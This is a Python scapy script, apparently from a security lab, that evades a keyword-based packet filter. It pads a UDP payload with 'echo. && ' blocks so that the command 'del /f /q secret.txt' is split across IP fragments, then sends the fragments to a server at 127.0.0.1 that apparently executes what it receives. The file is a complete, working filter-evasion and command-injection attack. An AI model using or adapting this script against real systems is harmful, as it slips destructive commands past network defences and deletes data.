from scapy.all import *
from scapy.layers.inet import IP, UDP, fragment
import time


#SETTINGS:
SERVER_IP       = '127.0.0.1'
SERVER_PORT     = 12345
SOURCE_PORT     = 54321

FRAG_SIZE       = 144 #IPayload size for each fragment in the IP layer
UDP_HEADER_LEN  = 8
IP_ID           = 0xBEEF

PAD_UNIT        = b"echo. && " #padding block / unit
KEYWORD         = b"del"
EXTRA_CMD       = b" /f /q secret.txt\n"

MAX_UNITS       = 200 #limit for number of pad unit


def find_safe_unit_count(fragsize, udp_hdr, pad_unit, keyword, extra, max_units):

    """
    By using "echo. &&" blocks, it returns the first number of unit 
    which "KEYWORD+EXTRA_CMD = "del /f /q secret.txt\n"" is not all together / adjacent,
    in any fragment.
    """

    udp_hdr_bytes = b"\x00" * udp_hdr

    for units in range(1, max_units):
        payload = pad_unit * units + keyword + extra
        full = udp_hdr_bytes + payload

        #Fragment Operation:
        frags = [full[i:i+fragsize] for i in range(0, len(full), fragsize)]

        #Safe if "del" does not seem together in any fragment
        if all(keyword not in frag for frag in frags):
            print(f"[+] Safe number of units: {units} (number of fragments: {len(frags)})")
            return units

    return None


def run_fragment_attack(unit_count):

    """
    Repeat "echo. &&" units as unit_count and then, send "del /f /q ..." command by fragmenting!
    """

    payload = PAD_UNIT * unit_count + KEYWORD + EXTRA_CMD
    pkt = IP(dst=SERVER_IP, id=IP_ID) / UDP(sport=SOURCE_PORT, dport=SERVER_PORT) / Raw(payload)
    frags = fragment(pkt, fragsize=FRAG_SIZE)

    print(f"[+] {len(frags)} fragment created, sending...")
    for i, f in enumerate(frags):
        print(f" -> Fragment {i}: offset={f.frag}, MF={int(f.flags.MF)}")
        send(f, verbose=False)
        time.sleep(0.05)

    print("[✓] Sending completed. Check the server's output, please.")




if __name__ == "__main__":

    #1) First, find that how many pad unit is enough !
    units = find_safe_unit_count(
        FRAG_SIZE, UDP_HEADER_LEN, PAD_UNIT, KEYWORD, EXTRA_CMD, MAX_UNITS
    )
    if units is None:
        print("[!] Could NOT found proper number of padding unit, the operation cancelling :(")
        exit(1)

    #2) Create packets and send them !
    run_fragment_attack(units)
